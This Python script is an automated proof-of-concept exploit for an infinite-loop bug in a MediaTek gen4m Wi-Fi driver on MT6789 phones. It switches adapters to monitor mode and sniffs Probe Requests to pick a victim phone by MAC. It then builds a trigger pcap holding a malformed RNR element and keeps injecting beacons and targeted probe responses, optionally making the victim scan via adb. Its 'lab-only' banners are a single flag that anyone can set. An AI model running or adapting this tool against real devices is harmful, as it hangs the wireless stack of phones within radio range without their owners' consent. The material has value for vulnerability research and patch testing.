#!/usr/bin/env python3
"""
Lab-only automated PoC driver for the MediaTek gen4m RNR infinite-loop bug.

Target: wlan_drv_gen4m_6789.ko (build 8c1d8558...), Redmi tanzanite / MT6789.
Bug:    scanParsingRnrElement @ 0x14381c
        Infinite loop triggered by RNR IE C9 04 B0 15 00 00 received during a
        cfg80211 scan.

Automated workflow:
  1. Select/configure one or two wireless interfaces into monitor mode on the
     chosen channel (injection interface + optional separate sniff interface).
  2. If no --target-mac is supplied, sniff Probe Requests to discover the
     victim STA and let you select it (or use --auto-select).
  3. Generate a random SSID_XXXX, produce a trigger pcap, and start injecting
     the malformed RNR Beacon / targeted Probe Response.
  4. Optionally trigger periodic scans on the disposable victim via adb.

SAFETY / AUTHORIZATION:
  * Use ONLY with a disposable test device/backup and an isolated local RF lab
    (shielded enclosure or low power, no external networks).
  * NEVER run against the primary phone or in a live network environment.
  * The tool requires --lab-only to configure adapters or transmit.
"""
import argparse
import os
import secrets
import shutil
import signal
import subprocess
import sys
import threading
import time

# Import the existing offline pcap generator from this directory.
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import rnr_dos_poc as gen  # noqa: E402


def run(cmd, check=False, capture=True, timeout=10.0):
    print("[cmd]", " ".join(cmd), flush=True)
    try:
        return subprocess.run(cmd, check=check, text=True,
                              capture_output=capture, timeout=timeout)
    except subprocess.TimeoutExpired as e:
        print(f"[!] Command timed out after {timeout}s: {' '.join(cmd)}",
              flush=True)
        out = e.stdout
        err = e.stderr
        if isinstance(out, bytes):
            out = out.decode(errors="replace")
        if isinstance(err, bytes):
            err = err.decode(errors="replace")
        return subprocess.CompletedProcess(cmd, 124, out or "", err or "")


def have(prog):
    return shutil.which(prog) is not None


def list_wireless_interfaces():
    if not have("iw"):
        return []
    r = subprocess.run(["iw", "dev"], text=True, capture_output=True)
    if r.returncode != 0:
        return []
    ifaces = []
    for line in r.stdout.splitlines():
        line = line.strip()
        if line.startswith("Interface "):
            name = line.split()[1]
            if name not in ifaces:
                ifaces.append(name)
    return ifaces


def select_interface(requested):
    if requested:
        return requested
    ifaces = list_wireless_interfaces()
    if not ifaces:
        raise SystemExit("[-] No wireless interfaces found via 'iw dev'.")
    print("[*] Wireless interfaces:")
    for i, name in enumerate(ifaces, 1):
        print(f"    {i}) {name}")
    if not sys.stdin.isatty():
        raise SystemExit("[-] Non-interactive shell: pass --iface explicitly.")
    while True:
        choice = input("Select interface number: ").strip()
        try:
            idx = int(choice)
            if 1 <= idx <= len(ifaces):
                return ifaces[idx - 1]
        except ValueError:
            pass
        print("Invalid selection.")


def get_host_macs():
    macs = set()
    try:
        names = os.listdir("/sys/class/net")
    except OSError:
        return macs
    for name in names:
        try:
            with open(f"/sys/class/net/{name}/address") as f:
                mac = f.read().strip().lower()
            if mac:
                macs.add(mac)
        except OSError:
            pass
    return macs


def valid_unicast_mac(mac):
    if not mac:
        return False
    if mac in ("ff:ff:ff:ff:ff:ff", "00:00:00:00:00:00"):
        return False
    try:
        first = int(mac.split(":")[0], 16)
    except (ValueError, IndexError):
        return False
    return (first & 0x01) == 0  # unicast; locally-administered bit may be set


def check_monitor_support(iface):
    """Best-effort warning; some vendor drivers do not advertise cleanly."""
    if not have("iw"):
        return
    info = run(["iw", "dev", iface, "info"])
    wiphy = None
    for line in info.stdout.splitlines():
        line = line.strip()
        if line.startswith("wiphy "):
            wiphy = "phy" + line.split()[1]
            break
    if not wiphy:
        return
    phy = run(["iw", "phy", wiphy, "info"])
    if "Supported interface modes" in phy.stdout:
        if "* monitor" not in phy.stdout:
            print(f"[!] Warning: {wiphy} does not list '* monitor' in "
                  f"Supported interface modes.", flush=True)


def configure_interface(iface, channel, unblock_rfkill=False):
    if os.geteuid() != 0:
        raise SystemExit("[-] Root is required to configure monitor mode/inject.")
    if not have("iw"):
        raise SystemExit("[-] 'iw' is required.")
    if unblock_rfkill and have("rfkill"):
        run(["rfkill", "unblock", "wifi"])

    # Disconnect while NetworkManager still manages the interface, then mark
    # it unmanaged so NM does not race to reconnect it.
    if have("nmcli"):
        run(["nmcli", "device", "disconnect", iface])
        run(["nmcli", "device", "set", iface, "managed", "no"])

    # Try to actively deauthenticate if a station connection remains.
    if have("iw"):
        link = run(["iw", "dev", iface, "link"]).stdout
        if "Connected to" in link:
            run(["iw", "dev", iface, "disconnect"])
        if have("wpa_cli"):
            run(["wpa_cli", "-i", iface, "disconnect"], timeout=5)

    # Warn if it still looks associated to a network.
    if have("iwconfig"):
        pre = run(["iwconfig", iface]).stdout
        for line in pre.splitlines():
            if "ESSID:" in line or "Access Point:" in line:
                print(f"[!] {iface} reports ESSID/AP before monitor switch: "
                      f"{line.strip()}", flush=True)

    r = run(["ip", "link", "set", iface, "down"])
    if r.returncode != 0:
        raise SystemExit(f"[-] Failed to bring {iface} down: {r.stderr.strip()}")

    # Prefer iw; fall back to legacy iwconfig for some Realtek vendor drivers.
    r = run(["iw", "dev", iface, "set", "type", "monitor"])
    if r.returncode != 0:
        if have("iwconfig"):
            r2 = run(["iwconfig", iface, "mode", "monitor"])
            if r2.returncode != 0:
                raise SystemExit("[-] Failed to put interface into monitor mode.")
        else:
            raise SystemExit("[-] Failed to put interface into monitor mode.")

    r = run(["ip", "link", "set", iface, "up"])
    if r.returncode != 0:
        raise SystemExit(f"[-] Failed to bring {iface} up: {r.stderr.strip()}")

    freq = gen.freq_for_channel(channel)
    chan_ok = False
    r = run(["iw", "dev", iface, "set", "channel", str(channel)])
    if r.returncode == 0:
        chan_ok = True
    else:
        r = run(["iw", "dev", iface, "set", "freq", str(freq), "HT20"])
        if r.returncode == 0:
            chan_ok = True
        elif have("iwconfig"):
            r = run(["iwconfig", iface, "channel", str(channel)])
            if r.returncode == 0:
                chan_ok = True

    info = run(["iw", "dev", iface, "info"])
    out = info.stdout
    print("---- interface info ----")
    print(out.strip())
    print("------------------------")
    if "type monitor" not in out:
        if have("iwconfig"):
            leg = run(["iwconfig", iface])
            if "Mode:Monitor" not in leg.stdout:
                raise SystemExit("[-] Interface is not in monitor mode.")
        else:
            raise SystemExit("[-] Interface is not in monitor mode according to iw.")
    if f"channel {channel}" not in out:
        # Some vendor drivers (notably out-of-tree Realtek) do not report the
        # monitor channel through iw. Fall back to legacy iwconfig and verify
        # the actual tuned frequency there.
        if have("iwconfig"):
            run(["iwconfig", iface, "mode", "monitor",
                 "channel", str(channel)])
            leg = run(["iwconfig", iface])
            leg_out = leg.stdout
            freq_g = f"{freq / 1000.0:g} GHz"
            freq_3 = f"{freq / 1000.0:.3f} GHz"
            freq_ok = (freq_g in leg_out) or (freq_3 in leg_out)
            link_out = run(["iw", "dev", iface, "link"]).stdout
            if "Connected to" in link_out:
                raise SystemExit(
                    f"[-] {iface} is still connected to a network.\n"
                    f"    Run: sudo nmcli device disconnect {iface}\n"
                    f"    and: sudo wpa_cli -i {iface} disconnect\n"
                    f"    then retry.")
            if ("ESSID:" in leg_out or "Access Point:" in leg_out):
                print(f"[!] Warning: iwconfig still shows stale ESSID/AP "
                      f"fields, but Mode:Monitor is set; continuing.",
                      flush=True)
            if "Mode:Monitor" in leg_out and freq_ok:
                print(f"[+] Verified monitor channel {channel} via iwconfig "
                      f"({freq_g}).", flush=True)
                chan_ok = True
            else:
                print("---- iwconfig ----")
                print(leg_out.strip())
                print("------------------")
        if not chan_ok:
            raise SystemExit(
                f"[-] Could not verify monitor channel {channel} on {iface}. "
                f"Fix the channel manually, e.g.:\n"
                f"    sudo iwconfig {iface} mode monitor channel {channel}\n"
                f"    iwconfig {iface}")


def restore_interface(iface):
    print(f"[*] Restoring {iface} to managed mode (not reconnecting).",
          flush=True)
    run(["ip", "link", "set", iface, "down"])
    r = run(["iw", "dev", iface, "set", "type", "managed"])
    if r.returncode != 0 and have("iwconfig"):
        run(["iwconfig", iface, "mode", "managed"])
    run(["ip", "link", "set", iface, "up"])
    if have("nmcli"):
        run(["nmcli", "device", "set", iface, "managed", "yes"])


def make_random_ssid():
    # Requested pattern: SSID_xxxx with 4 random hex characters.
    return "SSID_" + secrets.token_hex(2).upper()


def get_probe_ssid(pkt):
    from scapy.all import Dot11Elt
    if not pkt.haslayer(Dot11Elt):
        return None
    elt = pkt[Dot11Elt]
    while elt is not None:
        if elt.ID == 0:
            try:
                return bytes(elt.info).decode("utf-8", "replace")
            except Exception:
                return None
        nxt = elt.payload
        elt = nxt if isinstance(nxt, Dot11Elt) else None
    return None


def sniff_probe_requests(sniff_iface, timeout, victim_serial, scan_interval,
                         adb_bin="adb", settle_timeout=2.0):
    """Passively capture Probe Requests and return candidate STA MACs."""
    try:
        from scapy.all import AsyncSniffer, Dot11, RadioTap
    except ImportError as e:
        raise SystemExit(f"[-] scapy is required: {e}")

    host_macs = get_host_macs()
    candidates = {}
    stats = {"total": 0, "beacons": 0, "probes": 0}
    lock = threading.Lock()
    seen_first = set()

    def on_pkt(pkt):
        if not pkt.haslayer(Dot11):
            return
        d = pkt[Dot11]
        with lock:
            stats["total"] += 1
            if d.type == 0 and d.subtype == 8:
                stats["beacons"] += 1
            if d.type == 0 and d.subtype == 4:
                stats["probes"] += 1
        if d.type != 0 or d.subtype != 4:  # management / Probe Request
            return
        sa = (d.addr2 or "").lower()
        if not valid_unicast_mac(sa):
            return
        if sa in host_macs:
            return

        rssi = None
        if pkt.haslayer(RadioTap):
            try:
                rssi = int(pkt[RadioTap].dBm_AntSignal)
            except Exception:
                rssi = None

        ssid = get_probe_ssid(pkt)
        with lock:
            c = candidates.setdefault(
                sa, {"count": 0, "rssi": None, "ssids": set(), "last": 0.0})
            c["count"] += 1
            if rssi is not None:
                c["rssi"] = rssi
            if ssid:
                c["ssids"].add(ssid)
            c["last"] = time.time()
            first = sa not in seen_first
            if first:
                seen_first.add(sa)
        if first:
            ssid_disp = ssid if ssid else "<wildcard>"
            rssi_disp = f"{rssi} dBm" if rssi is not None else "n/a"
            print(f"[sniff] Probe Request SA={sa} RSSI={rssi_disp} "
                  f"SSID={ssid_disp}", flush=True)

    stop_evt = threading.Event()
    scan_thread = None
    if victim_serial:
        sniff_scan_interval = max(1.0, min(scan_interval, 2.5))
        scan_thread = threading.Thread(
            target=scan_trigger_worker,
            args=(victim_serial, sniff_scan_interval, stop_evt, 0.3, adb_bin),
            daemon=True)
        scan_thread.start()
        print("[*] Automatic victim scan trigger enabled during sniff.",
              flush=True)
    else:
        print("[*] Trigger a Wi-Fi scan on the disposable victim now "
              "(cmd wifi start-scan or toggle Wi-Fi).", flush=True)

    print(f"[*] Sniffing Probe Requests on {sniff_iface} for {timeout:.0f}s...",
          flush=True)
    sniffer = AsyncSniffer(iface=sniff_iface, store=False, prn=on_pkt)
    try:
        sniffer.start()
        time.sleep(0.3)
        deadline = time.time() + timeout
        first_candidate_time = None
        while time.time() < deadline:
            time.sleep(0.1)
            with lock:
                have_candidates = bool(candidates)
            if have_candidates:
                if first_candidate_time is None:
                    first_candidate_time = time.time()
                    print("[+] Probe Request captured; waiting briefly to "
                          "collect more candidates...", flush=True)
                elif time.time() - first_candidate_time >= settle_timeout:
                    break
    finally:
        try:
            sniffer.stop()
        except Exception:
            pass
        stop_evt.set()
        if scan_thread:
            scan_thread.join(timeout=2.0)

    items = []
    with lock:
        for mac, c in candidates.items():
            items.append((mac, c))
    items.sort(
        key=lambda kv: (kv[1]["count"],
                        kv[1]["rssi"] if kv[1]["rssi"] is not None else -999),
        reverse=True)
    if not items:
        print(f"[-] No Probe Requests captured. Monitor stats: "
              f"frames={stats['total']} beacons={stats['beacons']} "
              f"probes={stats['probes']}", file=sys.stderr)
        if stats["total"] == 0:
            print("    The monitor interface received no 802.11 frames at all. "
                  "Check channel tuning and whether this driver supports "
                  "monitor RX.", file=sys.stderr)
        else:
            print("    Frames were received, but none were Probe Requests. "
                  "The victim was probably not scanning during the capture "
                  "window.", file=sys.stderr)
    return items


def select_target(candidates, auto_select=False):
    if not candidates:
        return None

    print("\n[+] Probe Request candidates:")
    print("  #   STA MAC             Probes  RSSI       SSID(s)")
    for i, (mac, c) in enumerate(candidates, 1):
        rssi = f"{c['rssi']} dBm" if c["rssi"] is not None else "n/a"
        ssids = ", ".join(sorted(c["ssids"])) if c["ssids"] else "<wildcard>"
        print(f"  {i:<3} {mac:<19} {c['count']:<7} {rssi:<10} {ssids}")

    if auto_select or len(candidates) == 1:
        mac = candidates[0][0]
        print(f"[*] Selected target STA (auto): {mac}")
        return mac

    if not sys.stdin.isatty():
        print("[-] Multiple candidates and no TTY. Re-run with --auto-select "
              "or --target-mac.", file=sys.stderr)
        return None

    while True:
        choice = input(f"Select target index [1-{len(candidates)}]: ").strip()
        if not choice:
            choice = "1"
        try:
            idx = int(choice)
            if 1 <= idx <= len(candidates):
                mac = candidates[idx - 1][0]
                print(f"[*] Selected target STA: {mac}")
                return mac
        except ValueError:
            pass
        print("Invalid selection.")


def generate_pcap(out, channel, bssid, ssid, repeat, mode,
                  sta_mac=None, privacy=False, control=False):
    beacon, probe_resp = gen.build_frames(
        bssid, ssid, channel, sta_mac,
        benign=control, valid_rnr=False, privacy=privacy)
    frames = []
    if mode in ("beacon", "both"):
        frames.extend([beacon] * max(1, repeat))
    if mode in ("probe", "both"):
        frames.extend([probe_resp] * max(1, repeat))

    os.makedirs(os.path.dirname(os.path.abspath(out)), exist_ok=True)
    from scapy.all import wrpcap
    wrpcap(out, frames)
    print(f"[+] Generated {len(frames)} frames -> {out}")
    print(f"    SSID: {ssid}  BSSID: {bssid}  mode: {mode}")
    if sta_mac:
        print(f"    Probe Response DA: {sta_mac}")
    if control:
        print("    Control mode: malformed RNR IE omitted")
    else:
        print(f"    RNR IE: {gen.RNR_IE.hex()} "
              f"(model: nonterminating at offset 0)")
    return frames


def scan_trigger_worker(serial, interval, stop_event, initial_delay=1.0,
                        adb_bin="adb"):
    # Give injection a moment to start before the first victim scan.
    if stop_event.wait(initial_delay):
        return
    while not stop_event.is_set():
        base = [adb_bin]
        if serial and serial != "auto":
            base += ["-s", serial]
        commands = [
            base + ["shell", "cmd", "wifi", "start-scan"],
            base + ["shell", "su", "-c", "cmd wifi start-scan"],
        ]
        try:
            r = None
            for cmd in commands:
                r = subprocess.run(cmd, text=True, capture_output=True)
                if r.returncode == 0:
                    break
            msg = (r.stdout or r.stderr or "").strip().replace("\n", " ")
            print(f"[scan] adb rc={r.returncode} {msg}", flush=True)
        except FileNotFoundError:
            print("[scan] adb not found; stop automatic scan trigger.",
                  flush=True)
            return
        except Exception as e:
            print(f"[scan] trigger error: {e}", flush=True)
        stop_event.wait(interval)


def verify_injection(inject_iface, sniff_iface, pcap_path, bssid, ssid,
                     inter):
    """Send one test batch and verify the generated frames are actually on
    the air by sniffing from a separate monitor interface."""
    try:
        from scapy.all import AsyncSniffer, Dot11, Dot11Elt, rdpcap, sendp
    except ImportError as e:
        raise SystemExit(f"[-] scapy is required: {e}")

    pkts = rdpcap(pcap_path)
    bssid_l = bssid.lower()
    hits = [0]
    match_evt = threading.Event()

    def on_pkt(pkt):
        if not pkt.haslayer(Dot11):
            return
        d = pkt[Dot11]
        if d.type != 0:
            return
        a2 = (d.addr2 or "").lower()
        a3 = (d.addr3 or "").lower()
        if a2 != bssid_l and a3 != bssid_l:
            return
        if not pkt.haslayer(Dot11Elt):
            return
        elt = pkt[Dot11Elt]
        while elt is not None:
            if elt.ID == 0:
                try:
                    got = bytes(elt.info).decode("utf-8", "replace")
                except Exception:
                    got = ""
                if got == ssid:
                    hits[0] += 1
                    match_evt.set()
                break
            nxt = elt.payload
            elt = nxt if isinstance(nxt, Dot11Elt) else None

    print(f"[*] Injection self-test: sending 2 batches on {inject_iface} "
          f"while sniffing {sniff_iface}...", flush=True)
    sniffer = AsyncSniffer(iface=sniff_iface, store=False, prn=on_pkt)
    try:
        sniffer.start()
        time.sleep(0.4)
        for _ in range(2):
            sendp(pkts, iface=inject_iface, inter=inter, verbose=False)
        match_evt.wait(timeout=1.0)
        time.sleep(0.2)
    finally:
        try:
            sniffer.stop()
        except Exception:
            pass

    if hits[0] > 0:
        print(f"[+] Injection self-test PASSED: observed {hits[0]} matching "
              f"frame(s) on {sniff_iface}.", flush=True)
        return True
    print(f"[!] Injection self-test FAILED: no SSID={ssid} / BSSID={bssid} "
          f"frames observed on {sniff_iface}.", flush=True)
    print(f"    Likely causes: wrong channel on {inject_iface}, driver does "
          f"not support monitor TX injection, or adapters cannot hear each "
          f"other.", flush=True)
    return False


def inject_loop(iface, pcap_path, inter, batches, victim_serial,
                scan_interval, adb_bin="adb"):
    try:
        from scapy.all import rdpcap, sendp
    except ImportError as e:
        raise SystemExit(f"[-] scapy is required: {e}")

    pkts = rdpcap(pcap_path)
    if not pkts:
        raise SystemExit("[-] Generated pcap is empty.")

    stop_event = threading.Event()
    stop_requested = threading.Event()

    def _sig_handler(signum, _frame):
        print(f"\n[!] Signal {signum} received; stopping after current "
              f"batch...", flush=True)
        stop_requested.set()

    old_int = signal.signal(signal.SIGINT, _sig_handler)
    old_term = signal.signal(signal.SIGTERM, _sig_handler)

    scan_thread = None
    if victim_serial:
        scan_thread = threading.Thread(
            target=scan_trigger_worker,
            args=(victim_serial, scan_interval, stop_event, 1.0, adb_bin),
            daemon=True)
        scan_thread.start()
        print(f"[*] Automatic victim scan trigger enabled "
              f"(serial={victim_serial}, interval={scan_interval}s)")
    else:
        print("[!] No adb scan trigger configured. Keep the disposable victim "
              "continuously scanning while injection is running, e.g.:\n"
              "    while true; do cmd wifi start-scan; sleep 3; done",
              flush=True)

    print(f"[*] Injecting {len(pkts)} frames per batch on {iface} "
          f"at {inter*1000:.1f} ms spacing. Ctrl-C to stop.", flush=True)
    total = 0
    batch = 0
    try:
        while not stop_requested.is_set():
            sendp(pkts, iface=iface, inter=inter, verbose=False)
            batch += 1
            total += len(pkts)
            print(f"[+] batch {batch}: sent {len(pkts)} frames "
                  f"(total {total})", flush=True)
            if batches > 0 and batch >= batches:
                break
    except KeyboardInterrupt:
        print("\n[!] Injection stopped by user.", flush=True)
    finally:
        stop_event.set()
        signal.signal(signal.SIGINT, old_int)
        signal.signal(signal.SIGTERM, old_term)


def main():
    ap = argparse.ArgumentParser(
        description="Automated lab PoC: discover victim via Probe Request, "
                    "generate random-SSID trigger pcap, and inject it.")
    ap.add_argument("--lab-only", action="store_true",
                    help="REQUIRED acknowledgement that this is an isolated "
                         "lab with a disposable device only")
    ap.add_argument("--list-interfaces", action="store_true",
                    help="list wireless interfaces and exit")
    ap.add_argument("--iface", help="injection wireless interface "
                                    "(prompted if omitted and needed)")
    ap.add_argument("--sniff-iface", help="separate monitor interface for "
                                          "Probe Request discovery "
                                          "(default: same as --iface)")
    ap.add_argument("--channel", type=int, default=6,
                    help="2.4/5 GHz channel (default: 6)")
    ap.add_argument("--bssid", default="02:11:22:33:44:66",
                    help="trigger BSSID")
    ap.add_argument("--ssid", default=None,
                    help="trigger SSID (default: random SSID_xxxx)")
    ap.add_argument("--target-mac", default=None,
                    help="skip Probe Request discovery and use this victim MAC")
    ap.add_argument("--no-sniff", action="store_true",
                    help="skip Probe Request discovery")
    ap.add_argument("--sniff-timeout", type=float, default=20.0,
                    help="seconds to capture Probe Requests (default: 20)")
    ap.add_argument("--sniff-settle", type=float, default=2.0,
                    help="seconds to keep collecting after the first Probe "
                         "Request arrives (default: 2)")
    ap.add_argument("--auto-select", action="store_true",
                    help="automatically pick the candidate with the most "
                         "Probe Requests / strongest RSSI")
    ap.add_argument("--sniff-only", action="store_true",
                    help="capture and select target, then exit without injecting")
    ap.add_argument("--mode", choices=["beacon", "probe", "both"],
                    default="both",
                    help="frame type to inject (default: both; broadcast "
                         "Beacons plus targeted Probe Responses)")
    ap.add_argument("--repeat", type=int, default=100,
                    help="number of copies per frame in one pcap batch")
    ap.add_argument("--inter", type=float, default=0.01,
                    help="inter-packet delay in seconds (default: 0.01)")
    ap.add_argument("--batches", type=int, default=0,
                    help="number of batches (0 = infinite)")
    ap.add_argument("--out", default=None,
                    help="pcap output path (default under ../pcaps/generated/)")
    ap.add_argument("--control", "--benign", dest="control",
                    action="store_true",
                    help="control mode: omit the malformed RNR IE "
                         "(for validating channel/injection without "
                         "triggering the hang)")
    ap.add_argument("--privacy", action="store_true",
                    help="set Privacy capability bit in injected frames so an "
                         "unconfigured device is less likely to auto-join")
    ap.add_argument("--generate-only", action="store_true",
                    help="only generate the pcap; do not touch any interface")
    ap.add_argument("--no-verify", action="store_true",
                    help="skip the two-radio injection self-test")
    ap.add_argument("--unblock-rfkill", action="store_true",
                    help="run 'rfkill unblock wifi' before configuring")
    ap.add_argument("--restore", action="store_true",
                    help="restore selected interfaces to managed mode on exit")
    ap.add_argument("--adb", default="adb",
                    help="adb executable to use (default: adb)")
    ap.add_argument("--victim-serial", default=None,
                    help="optional adb serial of disposable victim (or 'auto' "
                         "for the only connected device); enables periodic "
                         "'cmd wifi start-scan' during sniff and injection")
    ap.add_argument("--scan-interval", type=float, default=5.0,
                    help="seconds between automatic victim scans during "
                         "injection (default: 5)")
    args = ap.parse_args()

    print("=" * 72)
    print("MediaTek gen4m RNR infinite-loop PoC (lab-only)")
    print("Target: scanParsingRnrElement @ 0x14381c")
    print("=" * 72)

    if args.list_interfaces:
        ifaces = list_wireless_interfaces()
        print("Wireless interfaces:", ", ".join(ifaces) if ifaces else "(none)")
        return 0

    if args.sniff_only and not args.lab_only:
        print("[!] --sniff-only configures a monitor interface; pass --lab-only.",
              file=sys.stderr)
        return 2

    if not args.lab_only and not args.generate_only:
        print("[!] Refusing to configure/inject without --lab-only.\n"
              "    Use only with a disposable victim and isolated RF lab.\n"
              "    Never run against the primary phone or external networks.",
              file=sys.stderr)
        return 2

    # Validate target loop model before doing anything.
    loop = gen.simulate_target_loop(gen.RNR_IE)
    if loop.get("result") != "nonterminating":
        print("[-] Internal error: RNR IE model is not nonterminating:",
              loop, file=sys.stderr)
        return 2

    # Random SSID avoids reusing a previously seen/saved open network name.
    ssid = args.ssid if args.ssid else make_random_ssid()
    if not args.ssid:
        print(f"[+] Random SSID for this run: {ssid}")

    if args.out:
        out = args.out
    else:
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        out = os.path.join(root, "pcaps", "generated",
                           f"rnr_poc_ch{args.channel}.pcap")

    # Offline pcap generation path (no interface changes, no transmission).
    if args.generate_only:
        target_mac = args.target_mac.lower() if args.target_mac else None
        generate_pcap(out, args.channel, args.bssid, ssid, args.repeat,
                      args.mode, sta_mac=target_mac, privacy=args.privacy,
                      control=args.control)
        print("[*] --generate-only: no interface was modified; nothing sent.")
        return 0

    iface = select_interface(args.iface)
    sniff_iface = args.sniff_iface or iface
    print(f"[*] Injection interface: {iface}")
    print(f"[*] Probe sniff interface: {sniff_iface}")
    if sniff_iface == iface:
        print("[*] Single-adapter mode: this same monitor interface will be "
              "used for Probe Request sniffing and frame injection.")

    # Configure both interfaces to monitor mode / selected channel.
    configured = []
    for dev in [iface, sniff_iface]:
        if dev in configured:
            continue
        print(f"[*] Configuring {dev} for monitor mode on channel "
              f"{args.channel} ({gen.freq_for_channel(args.channel)} MHz)")
        check_monitor_support(dev)
        configure_interface(dev, args.channel,
                            unblock_rfkill=args.unblock_rfkill)
        configured.append(dev)

    target_mac = args.target_mac.lower() if args.target_mac else None
    try:
        if target_mac:
            print(f"[*] Using supplied target MAC: {target_mac}")
        elif args.no_sniff:
            print("[*] --no-sniff: skipping Probe Request discovery.")
        else:
            cands = sniff_probe_requests(
                sniff_iface, args.sniff_timeout,
                args.victim_serial, args.scan_interval,
                adb_bin=args.adb, settle_timeout=args.sniff_settle)
            target_mac = select_target(cands, args.auto_select)
            if not target_mac:
                raise SystemExit("[-] Target selection failed; aborting.")
            if args.mode == "probe":
                print("[!] Note: Android often randomizes the scan MAC per scan. "
                      "If --mode probe does not trigger, use --mode both.",
                      flush=True)
            if args.sniff_only:
                print(f"[*] --sniff-only: selected {target_mac}; exiting.")
                return 0

        generate_pcap(out, args.channel, args.bssid, ssid, args.repeat,
                      args.mode, sta_mac=target_mac, privacy=args.privacy,
                      control=args.control)

        if sniff_iface != iface and not args.no_verify:
            if not verify_injection(iface, sniff_iface, out, args.bssid,
                                    ssid, args.inter):
                raise SystemExit(
                    "[-] Injection verification failed; aborting before "
                    "sustained injection.")
        elif sniff_iface == iface:
            print("[!] Injection self-test skipped: using the same interface "
                  "for sniffing and injection. Use --sniff-iface with a "
                  "second monitor radio to verify TX.", flush=True)

        inject_loop(iface, out, args.inter, args.batches,
                    args.victim_serial, args.scan_interval,
                    adb_bin=args.adb)
    finally:
        if args.restore:
            for dev in configured:
                restore_interface(dev)
        else:
            for dev in configured:
                print(f"[*] {dev} left in monitor mode. To restore:\n"
                      f"    sudo ip link set {dev} down\n"
                      f"    sudo iw dev {dev} set type managed\n"
                      f"    sudo ip link set {dev} up", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
